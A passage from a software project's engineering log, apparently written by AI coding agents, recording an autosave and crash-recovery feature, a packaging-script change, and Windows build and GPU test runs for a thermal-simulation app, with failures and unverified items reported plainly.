| Compact request list at 8,192 | `E16_RESOLUTION_UNMET`, same mesh and values as the row above | 0.25 mm | 73,950 | 6,579 at the largest | 65 s | 550 MB | 268.4645 K | 262.0706 K | 268.7460 K |
| Bath recipe (marking 0.5, floor 0.125 mm, 5 passes), budget 8,192 | `E16_RESOURCE_LIMIT` | 1 mm | 14,912 | 8,246 wanted | 5.5 s | not recorded | not recorded | not recorded | not recorded |
| Bath recipe, limits raised 64 times | `E16_RESOLUTION_UNMET` | 0.125 mm | 217,996 | not recorded | 371 s | 1.6 GB | not recorded | not recorded | not recorded |
| Marking 0.5, floor 0.0625 mm, 6 passes, limits raised 64 times | TargetMet | 0.0625 mm | 287,548 | 47,644 | 575 to 586 s | 2.2 GB | 268.347 K | 261.992 K | 268.629 K |
| [F] Default marking, floor 0.0625 mm, 6 passes, limits raised 64 times | TargetMet | 0.0625 mm | 121,802 | 18,166 | 206 s | 987 MB | 268.3845 K | 262.0289 K | 268.6661 K |
| [F] Default marking, floor 0.0625 mm, 6 passes, compact list at 8,192 | `E16_RESOURCE_LIMIT` (compact list 10,225) | 0.25 mm | 73,950 | 13,912 | 61 s | 551 MB | 268.4645 K | 262.0706 K | 268.7460 K |
| [F] Default marking, floor 0.0625 mm, 6 passes, budget 8,192, no compact list | `E16_RESOURCE_LIMIT` | 0.5 mm | 36,262 | 10,196 wanted | 19 s | 270 MB | 268.390 K | 262.200 K | 268.953 K |
| Uniform 1 mm | no check | | | | | | 268.0345 K | 262.312 K | 269.161 K |
| Uniform 0.5 mm | no check | | | | | | 268.1777 K | 262.046 K | 268.741 K |
| Uniform 0.25 mm (solid cap raised to 2,000,000; 1,484,800 solid voxels) | no check | | | | 19 to 28 s | 283 to 289 MB | 268.3328 K | 261.964 K | 268.614 K |
| Uniform 0.125 mm (caps raised to 13 and 20 million; run once) | no check | | | | 216 s | 2.1 GB | 268.4288 K | 261.940 K | 268.570 K |

For the Uniform rows the plate peak is the hottest cell centre and the source values are the value at the heated face, the cell value plus `q h / (2 k)` with `q` 878 kW/m² and `k` 390 W/(m K), computed in the probe by the engine's own formula for a source trace. The duty is 253.000 W in every row. Extrapolated from the four Uniform sizes, the hottest point tends to about 268.54 K and the source mean to about 261.93 K; these are estimates.

Per level of the run in the first [F] row (plate peak, source mean, source peak): 2 mm 266.6375, 262.5884, 268.8900 K; 1 mm 268.4736, 262.6245, 269.5999 K; 0.5 mm 268.3900, 262.2001, 268.9531 K; 0.25 mm 268.4645, 262.0706, 268.7460 K; 0.125 mm 268.4055, 262.0382, 268.6871 K; 0.0625 mm 268.3845, 262.0289, 268.6661 K. The step of the source peak at the last three levels is 0.207, 0.059 and 0.021 K.

Where the requests are at the level that runs out (8,192 of them): 62% on the long edges of the five enclosed bores, 19% on the perimeter of the die, the rest on bore faces, the die face, the bulk and the base; 66 at the boiling wall. The share figures come from the measuring agent's classifier and were reproduced by the checking agent, who did not audit its 4 mm proximity figure.

Not verified: anything on Windows or on the GPU engine; the compact list on any other template or on imported geometry.

### 1A.4 — Autosave and recovery (2026-11-25, Windows, branch `agent/e17/1a.4-autosave`, IN REVIEW)

Built on the owner's Windows machine in worktree `agent-ac450a0506aa6c40f`, from `agent/e17-e18-integration` at `9a7aaa21051aa011e5ead49f39e8d33575467121`. Code commit `3c4c67e4cff6589a59f2f59ec4a837e07c78cfdf`, test commit `3d4a6237ff1306642fa73fa29a4438731b546498`, then `3ec3aeb2` (a comment in the run history test). The commit after these changes only docs.

Machine: Intel Core i9-10900K, Windows 10 Enterprise 10.0.19044. Toolchain: w64devkit 2.8.0 at `D:\cryo-toolchain`, GCC 16.1.0, CMake 4.3.2, Ninja 1.13.2, preset `dev-w64devkit-full`. GPU: NVIDIA TITAN RTX, driver 621.24 (`nvidia-smi`; Windows driver version 32.0.16.2124), Vulkan apiVersion 1.4.357 (`vulkaninfo --summary`: `driverVersion = 621.24.0.0`).

What was built:
- `document_session.hpp` and `.cpp`: `AutosaveSession` (pimpl, no ImGui, no AppState). The files are `<state>/autosave/session-<id>.autosave.cryostudio.json`, `session-<id>.meta.json` (`{originalPath, savedAt}`) and `session-<id>.lock`, with id `<pid>-<system_clock ms>`. Paths are built through `std::u8string`.
  - Lock: on Windows, `CreateFileW` with `GENERIC_READ|GENERIC_WRITE|DELETE`, share 0, a null security attributes pointer (not inheritable) and `OPEN_ALWAYS`. On POSIX, `open(O_RDWR|O_CREAT|O_CLOEXEC|O_NONBLOCK, 0600)`, then `flock(LOCK_EX|LOCK_NB)` with an EINTR loop, then an fstat/stat inode check that the path still names the locked file. Platform helpers stay inside their `#ifdef`.
  - Scheduler: `tick()` on the UI thread. The interval is `max(60 s, 50 × t_serialize)` (D-E17-1), with `t_serialize` the time of the serialize callback, which the shell binds to `serializeDesignCopy()` (rulings 36, 49, 50). An autosave fires only when it is due, no item is active, nothing is queued or in flight, `documentDirty()` is true, and the document key differs from the last autosave's. A clean or unchanged check retries after 1 s.
  - Writer: one worker thread, a single queued slot. It writes the autosave, then the meta, each with `writeProjectFileAtomic`. It reports bytes, serialize ms, write ms and interval. It never calls `markDocumentSaved` or `markDocumentUnsaved`, fires no hook and knows nothing of `.cryoruns`.
  - `discardOwnAutosave()`: drop the queued write, wait for the one in flight, delete the autosave, then the meta.
  - `finish()` (clean exit): the same, then release and delete the lock, release every candidate, stop the worker.
  - `scan()`: a session whose lock is held or cannot be opened is skipped untouched. Otherwise the scan takes the lock (creating a missing lock file). A session with both an autosave and a meta becomes a candidate and keeps its lock held; any other is deleted with its `.cryo-tmp-*` leftovers. Only valid session names and regular files are touched; a session with a non-regular entry is left alone. Candidates are sorted newest first.
  - `adoptCandidate()`: the recovered candidate's autosave becomes this session's.
- `window_app.cpp`:
  - Startup: `resolveStateDirectory` is called once for the recent list and the autosave. An empty result turns autosave and recovery off. A failed `start()` logs `autosave: off for this session: ...` and shows one banner. Otherwise the scan runs and logs `recovery: N candidate(s)`.
  - Per frame: `autosaveTick` runs after the frame's edit commit, with item active = `IsAnyItemActive() || documentEditOpen`. Each write logs `autosave: <bytes> bytes, serialize <ms> ms, write <ms> ms, next in <s> s`; the first failure also shows a banner. The "Recover unsaved work?" modal (Recover, Discard, Later) shows only while the session is not busy.
  - Recover (the `replaceDocument` port): `loadDesign`, then `markDocumentUnsaved`, empty path, `recoveredFrom = meta.originalPath`. The title is `<file> (recovered)*`; Save As defaults to the original path.
  - Save, and every successful Open, Open Recent, New and demo, calls `discardOwnAutosave()`. A clean exit calls `finish()`; fatal returns skip it, so their autosave stays recoverable.
- Tests: `document_session_test.cpp` (test 8, the autosave part of test 7, the timing), `run_history_session_test.cpp` (2E test 7's autosave case), `window_lifecycle_e2e.cmake` (test 9's recovery case, two runs). `CMakeLists.txt`: the document_session test also compiles `window_startup.cpp`, `plate_import.cpp` and `export_write.cpp`, links `cryo_app cryo_plate nlohmann_json`, and gets `CRYO_VALIDATION_DIR`.
- No contract header changed (no `app_state.hpp`, `graph_types.hpp` or `types.hpp` edit; `document_session.hpp` has no [F] banner), so no E17-F1 row was added. No chrono in libs/plate or libs/conduction (no library file changed).

Serialize timing (B17, P25). `validation/designs/cpu-evap-import.design.json` with `validation/meshes/cpu-evap.stl` imported, `serializeDesignCopy()` timed 11 times in `cryostudio::document_session`:
- targeted run: `autosave timing: cpu-evap-import.design.json + cpu-evap.stl: 1587823 bytes, serializeDesignCopy median 8.71 ms (min 8.47, max 8.86), interval 60 s`
- full battery: `... 1587823 bytes, serializeDesignCopy median 8.39 ms (min 8.31, max 8.62), interval 60 s`
- So the interval is the 60 s floor: 50 × 8.7 ms = 0.44 s. A larger STL was not timed; none was at hand. Linux timing: not executed here.

Commands (PowerShell, `$env:PATH = "D:\cryo-toolchain\w64devkit\bin;" + $env:PATH`, `$env:CRYO_TOOLCHAIN_ROOT = "D:\cryo-toolchain"`, in `native/`):
- `cmake --preset dev-w64devkit-full`.
- `ninja -C build\dev-w64devkit-full -k 0`: one failure, `FAILED: [code=1] apps/cryostudio/CMakeFiles/cryostudio_plate_panel_model_test.dir/tests/plate_panel_model_test.cpp.obj`. It is a `-Werror=maybe-uninitialized` on `PlateChannelsUI::inlet` and `outlet` at `plate_panel_model_test.cpp:1432` to `1434` (E18 2B.5, `782298ef`), in a file and include chain this step does not change; everything else built. Pre-existing on the base (the coordinator's verification run on `9a7aaa21`). Not fixed: outside the change table.
- `ctest --test-dir build\dev-w64devkit-full --output-on-failure -R "cryostudio::(document_session|run_history_session)|gpu::window_lifecycle"`. My cases in `cryostudio::document_session` print no `FAIL` line; its only output is the three recent-list `FAIL` lines below and the timing line. `cryostudio::run_history_session`: `Passed    0.18 sec`. `gpu::window_lifecycle`: `active_worker: exit Process terminated due to timeout`.
- `ctest --test-dir build\dev-w64devkit-full --output-on-failure` (full battery, serial): `98% tests passed, 6 tests failed out of 304`, `Total Test time (real) = 419.38 sec`. The six:
  - `cryostudio::plate_panel_model` (Not Run): its object does not compile (above).
  - `cryostudio::document_session` (Failed). Three 1A.3 recent-list cases fail: "one invalid UTF-8 entry, a number, null and a relative path drop only themselves", "an overlong UTF-8 entry is dropped" and "a genuine U+FFFD in valid UTF-8 is kept, not dropped as repair debris". The same three fail, and nothing else, in the base test built by hand: `document_session.cpp`, `.hpp` and `tests/document_session_test.cpp` from `9a7aaa21`, compiled with this build's flags and linked against its libraries. That run printed only those three `FAIL` lines and exited 1. Every 1A.4 case in the test passes. Not touched (1A.3 code).
  - `gpu::window_lifecycle` (Failed). The pre-existing case `active_worker` (`--demo-run r290-chiller-1kw --frames 60`) exceeds its 20 s per-case timeout before the 1A.4 cases run. On this machine 60 frames take 29.0 s with no other cryostudio.exe running: three timed runs of this build, and the same 29.0 s for `--frames 60` with the base binary (a copy of the verification lane's `9a7aaa21` build). `--frames 2` takes 0.5 s. That is about 0.48 s a frame, a frame-pacing property of this machine, not load. Re-run alone: same timeout.
  - `gpu::plate_couple_parity` (Failed: `FAIL: 0.5mm: GPU self-rerun byte-identical`; failed again when re-run alone), `plate::singlephase_golden_test` (Failed: `plate-sp-waterblock — canonical dump differs from the committed native self-golden at byte 22`) and `cryostudio::plate_e2e_generator` (Failed at `plate_e2e_generator.cmake:78`). All three are red on the unchanged tip per the coordinator's verification run; they are pin and parity items, untouched here. The verification lane may have run GPU work at the same time as this battery.
- After `3ec3aeb2` (a comment only): `ninja` rebuilt `cryostudio_run_history_session_test`. Re-running `-R "cryostudio::(document_session|run_history_session)"` gave `run_history_session` Passed, and `document_session` with only the three base failures.

Test 9, the recovery case. Under ctest it is not executed: the script stops at `active_worker` first. To run it, a scratch copy of `window_lifecycle_e2e.cmake` with only `TIMEOUT 20)` changed to `TIMEOUT 60)` (three places; `diff` shows nothing else) was run with ctest's own arguments from `build/dev-w64devkit-full/apps/cryostudio`.
- Every case through `recovery_scan` and `recovery_clean` passed. The script reached its last check, which fails: `A frame-limited run wrote to ambient recent state: .../window-env-e5a00f3f/appdata/CryoStudio`.
- That folder held only `imgui.ini` and `crashes/`. No `recent.json` and no `autosave/`.
- The base binary makes the same folder: run with a fresh `APPDATA` and `--frames 2`, it prints `imgui.ini: ...\appdata\CryoStudio\imgui.ini` and leaves `CryoStudio\imgui.ini` and `CryoStudio\crashes` (`crash_handler.cpp` resolves `%APPDATA%\CryoStudio\crashes`). So the 1A.3 "no CryoStudio folder under any default" assertion fails on Windows at the base for a reason outside 1A.4. It is kept as it is.
- The recovery case asserts:
  - run 1, required markers `recovery: 1 candidate`, `close: unsaved prompt`, `rendered 8 frames`, `shutdown clean`; forbidden `close: clean exit` and `autosave:`
  - after run 1, the folder holds exactly the planted triple, with unchanged SHA-256; the unpaired autosave and its `.cryo-tmp-5151-1` are gone
  - run 2, required `close: clean exit`, `shutdown clean`; forbidden `close: unsaved prompt`, `rendered 8 frames`, `recovery:`
- The scratch folders that the failed runs left under the build tree were removed.

Negative control. A scratch copy of `document_session.cpp` with `s.drainWriter();` removed from `discardOwnAutosave()` was linked with this build's test objects. Besides the three base lines, it failed "no autosave file exists after the delete returns" and "the write that was in flight does not reappear after the delete". The delete-during-write case therefore tests the drain.

Readings for review, not yet accepted:
- Delete order. The spec deletes autosave, meta and lock on Save; D-E17-12 holds the POSIX lock for the life of the session. Save, Don't Save and every replace delete the autosave and then the meta; the lock is deleted only by a clean exit. The ruling governs.
- Later releases every candidate's lock and keeps the files, so the next launch offers them again. Escape is Later. Recover releases the other candidates the same way, one design at a time. A Recover cancelled at the save prompt, or one that fails, shows the modal again, since the candidate is still held.
- "Modified" for the autosave is `documentDirty()`, the key against the last save or load (rulings 13 and 49). A pending transient draft is not in `serializeDesignCopy()`'s bytes and does not count. No Workshop flush runs before an autosave.
- "Item active" includes an open document edit (a canvas drag between frames), not only `ImGui::IsAnyItemActive()`.
- If this session's own lock cannot be taken, recovery is off too (the scan needs the folder and a session identity). One banner.
- Save As on a recovered design passes the full original path as the dialog's default name (`IFileDialog::SetFileName`; zenity `--filename`). On Windows a non-ASCII path in that default goes through the existing byte-widening of `saveDesignDialog`; not changed here (not in the change table).
- The recovered design's autosave is adopted: renamed to this session's, so a second crash before the next edit still has it. Its meta keeps the original path.

Not verified:
- The POSIX branch: `flock`, `O_CLOEXEC`, the inode check, `gmtime_r`, the `0700` permissions and the POSIX-only test cases. None of it is compiled on this machine. The Linux run (B3) is its first compile.
- The modal on screen and its three buttons by hand; the recovered title in a real window; Save As's default in the real dialog.
- A real Windows end task, logoff or crash followed by a relaunch (spec 1A test 11 step 8, for 1A.6's manual pass).
- A redirected or roaming `%APPDATA%`; a state folder on a network drive.
- The banner for a lock failure in a real window (the unit test checks only `start()`'s error).

Not executed here:
- `gpu::window_lifecycle`'s recovery case under ctest (blocked by `active_worker` above).
- The Linux timing; wincross; the web gate. No file under `src/`, `validation/`, `scripts/` or the package files changed.

### 1D.5 — Packaging and release notes (2026-11-25, Intel i9-10900K / Windows 10 Enterprise 10.0.19044, branch `agent/e17/1d.5-packaging`, in review)

Built on `origin/agent/e17-e18-integration` at `9a7aaa21051aa011e5ead49f39e8d33575467121` (the 1D.5 claim commit). Code commit `1dadfaa7d30dec74c2e28e8546bd514d00e37b59` changes `scripts/native/release.ps1` and `docs/RELEASE-NOTES.md`; the evidence commit after it is docs-only. No native build, ctest or GPU run was made: nothing under `native/` changed, and this PC has a TITAN RTX on driver 431.36 (Vulkan 1.1.99), which cannot run the lane. Compiler, CMake and Ninja versions: not used.

Commands and the output relied on:
- `[Parser]::ParseFile('scripts/native/release.ps1', ...)` then `errors: $($e.Count)`: `errors: 0`.
- Copy block run in isolation (the lines from `Step 'copying docs\user -> docs'` through `$userDocs | Copy-Item -Destination $docsDir`, extracted and run with `Step` and `Fail` stubs, `$src` the worktree and `$pkg` a scratch folder): the scratch `docs` folder then listed `getting-started.md` and `solidworks-export.md`, and nothing else. Negative control, `$src` an empty folder: `FAIL: docs\user\getting-started.md is missing in the clone`.
- Default of the GPU toggle read in code: `bool plateGpuEngine{false};` (native/apps/cryostudio/window_app.cpp:304); the toggle is `checkboxLine("plate-gpu-engine", "GPU (Vulkan f64)", ...)` (ui/platelab/controls_panel.cpp:1193), so "by default" is accurate.
- `resolveHelpTarget` (ui/help_links.cpp) joins `<exeDir>\docs\<file>`, so a flat `docs` folder is what Help opens.
- `git diff --quiet main -- package.json package-lock.json`: exit 0 (identical). `node_modules` is a directory junction to the main checkout's, ignored and not committed.
- `npm run gates:web` (exit 0): `tsc -b` and `oxlint` printed no errors; `Test Files  137 passed (137)`, `Tests  2125 passed (2125)`, `Duration  1574.69s`; `All 48 goldens match. ✓`. The machine was shared with two other vitest runs, which explains the duration.

Recorded, accepted: the version flow and the "private repo release" wording are untouched (D-E17-7; D-E17-9 is the owner's).

Not executed here:
- The release lane (`powershell scripts/native/release.ps1`): not executed, it waits for the owner's version and a Vulkan 1.2 driver. So `release: OK - <zip>`, the smoke line `matches sync=1`, and the presence of `docs\getting-started.md` and `docs\solidworks-export.md` in a real package are unverified.
- The packaged-exe Help check (Help > Getting started guide opens the local copy): not executed.
- The About line check (`Release: Cryo Studio <version> (<commit>)` with the `RELEASE.json` name): not executed.
- The `reports\` ledgers of the lane: none exist.

### Windows battery on the integration tip (2026-11-25, i9-10900K / TITAN RTX)

A verification run under `docs/design/e17-e18-windows-handoff.md`; no code, test, pin or golden changed. Commit tested: `9a7aaa21051aa011e5ead49f39e8d33575467121` (`origin/agent/e17-e18-integration`, local evidence branch `agent/e17/windows-battery-run`). The evidence commit after it is docs-only. Machine: Intel Core i9-10900K (10 cores), 32 GB, Windows 10 Enterprise 10.0.19044, shared with two other executors that built and ran tests at the same time. GPU: NVIDIA TITAN RTX, driver 621.24 (the handoff records name an RTX 5080 / i9-13900K). Toolchain: w64devkit GCC 16.1.0 (`g++.exe (GCC) 16.1.0`), CMake 4.3.2, Ninja 1.13.2. Preset `dev-w64devkit-full`, build folder `native\build\dev-w64devkit-full`. The CoolProp submodule was checked out at its pin `ba21c74f` (v6.6.0); a plain `submodule update` stalled on the msgpack-c clone, so it was completed with `--reference` to the main checkout (no content difference).

**Commands as run and the output relied on**

- `cmake --preset dev-w64devkit-full` then `ninja -C build\dev-w64devkit-full`: stopped at step 607 of 952 with one compile error. `ninja -k 0` then built everything else (`Linking CXX executable apps\cryostudio\cryostudio.exe`) and ended `ninja: build stopped: cannot make progress due to previous errors.` The one failing object is `apps/cryostudio/CMakeFiles/cryostudio_plate_panel_model_test.dir/tests/plate_panel_model_test.cpp.obj`: `variant:1709:24: error: ... PlateChannelsUI::inlet ... may be used uninitialized [-Werror=maybe-uninitialized]`, and the same for `outlet`, at `plate_panel_model_test.cpp:1432` (`cryo::app::PlateChannelsUI channels;`). GCC 16.1 with `-Werror` rejects it; the test executable does not exist.
- `ctest --test-dir build\dev-w64devkit-full --output-on-failure`: `98% tests passed, 6 tests failed out of 304`, `Total Test time (real) = 552.70 sec`, exit 8. 298 passed, 5 failed, 1 Not Run, 0 skipped.
- Each failure was re-run alone with `ctest -R ... -V --output-on-failure`: all five failed again and `plate_panel_model` is Not Run again. The `gpu::` failures were repeated while another executor may have been using the GPU.
- `ctest -L shader`: 29 of 29 `spirv_current::*` passed (also counted inside the full run). `ctest -L gpu`: 19 tests, 17 passed, 2 failed (`gpu::plate_couple_parity`, `gpu::window_lifecycle`), 0 skipped, 47.16 s.
- `Select-String build.ninja 'ffp-contract=off'`: C++ rule `FLAGS = -O3 -DNDEBUG -std=c++20 -w -ffp-contract=off`; `canary::fp_contract` Passed.
- `cryoparity.exe --backend cpu --check-determinism --out <scratch>`: `determinism: OK (two ledgers byte-identical ... backend=cpu)`, `summary: total=48 pass=7 fail=0 skip=41 delegated=41`, exit 0. Same with `--backend gpu`: `determinism: OK ... backend=gpu`, `conduction=gpu`, same summary, exit 0.
- `scripts/native/run-gpu-gates.ps1 -BuildDir native\build\dev-w64devkit-full -OutDir <scratch>`: exit 1, no `gpu-<sha>.json` written. Under Windows PowerShell 5.1 its `& ctest ... -L gpu -V 2>&1` line (line 88) turns ctest's `Errors while running CTest` stderr line into a terminating error as soon as a gpu test fails, so the script stops before the report; the two failing gpu tests above are why ctest printed it.

**Failures, with the key output**

- `gpu::plate_couple_parity` (P3): `FAIL: 0.5mm: GPU self-rerun byte-identical`. Device line: `gpu - NVIDIA TITAN RTX [precond=mg ...] [chunk=twotier f=10 p=50]`. The three parity cases pass with headroom (`|dT|inf` 2.185e-04, 2.540e-04, 7.225e-04 K against 1e-3). Fails in the full run, in the isolated re-run and in `-L gpu`.
- `plate::singlephase_golden_test` (P9): `canonical dump differs from the committed native self-golden at byte 22 of 699172/699169`; committed `"Rjc":0.11817267764116196`, actual `"Rjc":0.11817267764113865` (the leading `T` values read the same). Observed: `engine e7-sp-native-1.1.0, Tmax 326.41790453979922 K, TbaseAvg 323.63453552822773 K, Rjc 0.11817267764113865 K/W, ch0 dP 64.340547297644662 Pa, ch0 hMean 1982.2163344459675 W/m2K, 0 warning(s)`. The committed file is 699172 bytes; the Windows dump is 699169 bytes.
- `cryostudio::document_session`: three failures, all in the recent-list loader: `one invalid UTF-8 entry, a number, null and a relative path drop only themselves`; `an overlong UTF-8 entry is dropped`; `a genuine U+FFFD in valid UTF-8 is kept, not dropped as repair debris`. The passing checks print nothing, so the C3 and C4 case names are not individually visible.
- `gpu::window_lifecycle` (P2, C13): `window_lifecycle_e2e.cmake:32 active_worker: exit Process terminated due to timeout`, stdout and stderr empty. The cases `basic`, `workshop`, `open_design` and `gpu_honored` before it passed. The script gives every case `TIMEOUT 20`. By hand, `cryostudio.exe --demo-run r290-chiller-1kw --frames 60 --state-dir <scratch>` printed `demo-run: Run fired`, `rendered 60 frames`, `shutdown clean` and exited after 29.06 s, so the case is slower than its 20 s timeout on this loaded machine, not wrong. (Whether it passes on an idle machine is not known.)
- `cryostudio::plate_e2e_generator` (P14): `the dump bytes changed: SHA-256 fa25b415d074a7be4e2719fad79536ac9ae8704f57a763a9adf1cea007718c76, pinned ee2e056e8df533723935eab9d37fd0a7e5a03af28f51a11b5dce2cc838dccc1f`. The design pin and OUT1 == OUT2 check passed (`plate_e2e_generator_mesh` passed).
- `cryostudio::plate_panel_model`: Not Run (executable not built; compile error above).

**Result by id**

- S1/P1: failed - 304 tests registered as expected (275 + 29); 298 passed, 5 failed, 1 Not Run, 0 skipped; build also failed on one test target (see above).
- S3: passed - 29 of 29 `spirv_current::*` (glslang present).
- S4/S19: failed - 19 gpu tests, 0 skipped, 17 passed; `gpu::plate_couple_parity` and `gpu::window_lifecycle` failed.
- S5/P28: partly passed - `cli_options`, `export_write`, `help_docs`, `e16_defaults`, `file_dialog`, `app::project_file_io`, `window_staging`, `png_write`, `export_e2e_plate`, `export_e2e_cycle`, `export_stamp`, `export_tables`, `export_field_vtk`, `plate_import`, `plate::thin_features`, `plate_e2e_thin`, `sweep_plate_e0`, `sweep_cycle_demo1`, `window_frame_renderer`, `run_fingerprint`, `plate::adaptive_geometry`, `plate::adaptive_channels`, `plate::adaptive_plate`, `plate::cold_plate_generator`, `app::run_record` passed; `document_session` failed; `plate_panel_model` not executed.
- S7: passed - both cryoparity runs exit 0, ledgers byte-identical (above).
- S9/P5: failed - no GPU report produced (script aborted, exit 1); status `pass` could not be read. Device seen by the tests: NVIDIA TITAN RTX.
- S12: passed - `-ffp-contract=off` is on the C++ compile line; `canary::fp_contract` passed.
- P2: failed - `gpu::window_lifecycle` fails on the 20 s `active_worker` timeout (above).
- P3: failed - `gpu::plate_couple_parity` fails the 0.5 mm GPU self-rerun byte check; the 20-run main-versus-tip procedure was not run (instructed not to).
- P7: passed - `waterblock uniform ... exitRiseK=2.392336720858 mixedExitT=302.392336720858 duty=199.999145827662 totalPower=200` (pin 2.3923 K +- 0.02 K; Linux 2.39233672080172). `cryostudio::e16_defaults` passed.
- P8: passed - `adaptive-hmm-0.1.2`; all bath templates and `thermetery-2hp-404a-14900k` ran `ok=1` (404a: `resolution=2`, budget exhausted, as before); `plate::cold_plate_generator` prints `AdaptivePlateField::algorithmVersion = adaptive-hmm-0.1.2`; `app::run_record` passed.
- P9: failed - observed `Rjc 0.11817267764113865`, 699169 bytes against committed 699172 bytes (above). Not re-minted.
- P10: passed - `cryostudio::solver_thread` passed.
- P11: passed - `cryostudio::plate_e2e_loop_secondary_curve` passed.
- P12: passed - `closureIterations == 3` (ua) and `== 6` (cycle).
- P13: passed - `plate::source_body`, `props::custom_table`, `plate::singlephase_unit` passed.
- P14: failed - dump SHA-256 observed `fa25b415d074a7be4e2719fad79536ac9ae8704f57a763a9adf1cea007718c76`, pinned `ee2e056e8df533723935eab9d37fd0a7e5a03af28f51a11b5dce2cc838dccc1f`; `plate_e2e_generator_mesh` (design pin) passed.
- P15: passed - parallel mesh `9185c86dbbd8a497`, serpentine mesh `9a7c695c91249a5b`.
- P16: passed - E0 `dd6c7aaf95a8d61b`, E1 `c5a347c6a8e349ab`, flooded `cb88fc52347d5595`, demo1 cycle `a612d24e0a612af5`, E0 loop `5158a79f0bd0559c`.
- P17: passed - `2x2 PNG: 79 bytes, fnv1a64 740e1380aeba8d53`.
- P18: failed for five of seven; 1 thread equals 4 threads for all seven. Observed (Windows x86-64): setpoint `a980124c8c1e569d2b6e01b520c4df330ddb4b231b2a56ea8659f723534cc5ce` (expected `7d6f621b...`); UA `2a70acc02c60aab496b5ca3c5180d26dd7a09aa613602bfc0739b3b4291d9a31` (expected `925e82eb...`); cycle `12557bffbbbd8057a1520904b3448366b1ece2b086aa1240352177d29d036ddd` (expected `3dba0a7a...`); curve `6e2f2f7c60c05ba88f7628b3b7a500abd93906e85b6814211174abe6d841e2cd` (expected `8d4c6aa5...`); heat arm `aea1b51492a40423602e973dffad10004787c592d326e785ea727b97e84e7077` (expected `3b9f915e...`); series-e0 `55ba4737c2eb9b73418d18b9f91344cbd842a10d5019e8d54ced2d729fa789e0` matches; 2x1 `43c38881cc227567cff04e32006c643dab1f566cbe6f1b1941be0e3a2d40397f` equals the E15 x86-64 value, not the aarch64 `0b0cf7f8...`. The heat arm used a scratch copy of the curve fixture with `, "heatToFluid": true` inserted after `"efficiency": 0.6`.
- P19: passed - `cryostudio::transient_golden`: all five `plate-e9-*` byte-match, including `dynpool-pulse` (9989 bytes) and `gamma-film` (43088 bytes); `CRYO_GOLDEN_BYTE_REFERENCE` left OFF.
- P20: passed - `clamp arm refuses, led by PUMP_CURVE_NO_INTERSECTION (floor-boundary residual guard)`.
- P21: no pin was re-minted, widened or edited.
- P29 (swapchain): `swapchain format: 44, colorspace: 0, present mode: 2 (FIFO=2)` on the TITAN RTX. Whether the surface reports `TRANSFER_SRC` was not checked.
- Incidental (not the P22 procedure, loaded machine): `waterblock-explicit-adaptive ... seconds=42.6483 ... outerIterations=24 ... cells=23670 ... E16_RESOLUTION_UNMET`, `peakWorkingSetBytes=304377856` (a process peak shared by nine cases).
- Not executed (by instruction, or waits for a person or the owner): P3 20-run procedure, P4, P6, P22 to P24, release.ps1, S8, S11, H1 to H8, M ids, C8 to C10 and C14 by hand.

Not verified: the failure of `gpu::window_lifecycle` and `gpu::plate_couple_parity` on an idle machine; anything at a window.

### Windows P3, P22 and P24 runs (2026-11-25, i9-10900K / TITAN RTX)

A verification run under `docs/design/e17-e18-windows-handoff.md` (P3, P22, P24); no code, test, pin or golden changed. Debug prints used for P3 step 2 existed only in scratch worktrees and were discarded with `git checkout -- .`; nothing of them was committed or pushed. Machine: Intel Core i9-10900K (20 logical processors), 32 GB, Windows 10 Enterprise 10.0.19044, NVIDIA TITAN RTX driver 621.24; w64devkit GCC 16.1.0. This CPU is not the i9-13900K of the Linux and E16 records, so the times are not comparable with them. Every timed or GPU run started with no `ninja`, `cc1plus`, `ctest` or `cryostudio*` process running, and the runs went one at a time.

Commits and builds:

- Integration tip `9a7aaa21051aa011e5ead49f39e8d33575467121`, preset `dev-w64devkit-full`, the build of the earlier battery entry (`native\build\dev-w64devkit-full`, reused read-only) for the P3 and P22 runs; a second scratch checkout of the same commit, preset `dev-w64devkit`, only for the P3 prints.
- Main `195252ed0112a1ef16621591ae51c4fb975f2342`, preset `dev-w64devkit` (GPU on, CoolProp off); `ctest -N -R couple_parity` lists `gpu::plate_couple_parity` there (Test #109), so the lighter preset registers it.
- `f8a3f010ca96c9280c1c803f24635d6f6c7c2240` (platform step P5) and its parent `750efbb8acea8bcff0ca858aead33dc76f3e78a5`, each in its own detached worktree, preset `dev-w64devkit`, `ninja -k 0 cryostudio_e16_benchmark` (143 of 143 steps, no failures).

**P3 - `gpu::plate_couple_parity`**

- Commands: 20 times `ctest --test-dir <build> -R "gpu::plate_couple_parity" --output-on-failure` per commit, exit code counted. Tip: `pass=0 fail=20`. Main `195252e`: `pass=0 fail=20`. All 40 runs print the same line: `FAIL: 0.5mm: GPU self-rerun byte-identical`. The three parity cases pass with the same numbers on both commits: `|dT|inf` 2.185e-04, 2.540e-04 and 7.225e-04 K against 1e-3 (headroom 4.576x, 3.937x, 1.384x), outer iterations gpu = cpu (12, 11, 12), `perf 0.5mm (230k cells): GPU 3.90 s, CPU 4.0 s`. Device line: `gpu - NVIDIA TITAN RTX [precond=mg l<=4 nu=1 nuc=12 as=4 ac=200 nmin=30000] [chunk=twotier f=10 p=50]`. So the failure predates E17 on this machine: main fails 20 of 20 too.
- Prints (scratch only, in `GpuBackend::solve`, `native/libs/conduction/src/vk/cg_gpu.cpp`): one stderr line per solve with `fallbackReason()`, `ConductionSolution::iterations` and an FNV-1a 64 hash of the final temperature vector `T`. Three `ctest -V` runs on the tip commit and three on main, same prints. Results, identical on both commits and in all six runs:
  - `fallback=''` on every one of the 76 logged solves per run: no silent per-solve CPU fallback happened.
  - 50 solves of the 28,800-cell cases: each GPU solve and its self-rerun give equal hashes and equal iteration counts (deterministic).
  - 26 solves of the 230,400-cell 0.5 mm case, two coupled runs of 13 outer solves each: the iteration counts are equal pairwise (`30/30/20/20/20/20/20/20/20/20/20/20/10` in both runs) but all 13 hash pairs differ, starting from the first solve (`3eb3473163d496fa` against `8696670374e06361`). Both sequences are themselves identical across all six runs and both commits. The self-rerun therefore differs deterministically, not randomly: the second `runCoupledChannels` on the same arguments starts the first solve from different state (a reused device arena or warm start; inference), and it does so from the first CG solve, before any outer-loop feedback.
  - This does not support the missing-transfer-barrier candidate as a race (a race would vary between runs); it also rules out the silent CPU fallback candidate. Left to the owner; the gate and its tolerance were not touched.
- Environment variables, one run each, tip build and main build, all four `exit=8`:
  - `CRYO_GPU_PRECOND=cheb` (device line `[precond=cheb k=3 a=30]`): `0.5mm |dT|inf=5.514e-04 K headroom=1.814x`, still `FAIL: 0.5mm: GPU self-rerun byte-identical`, same on tip and main.
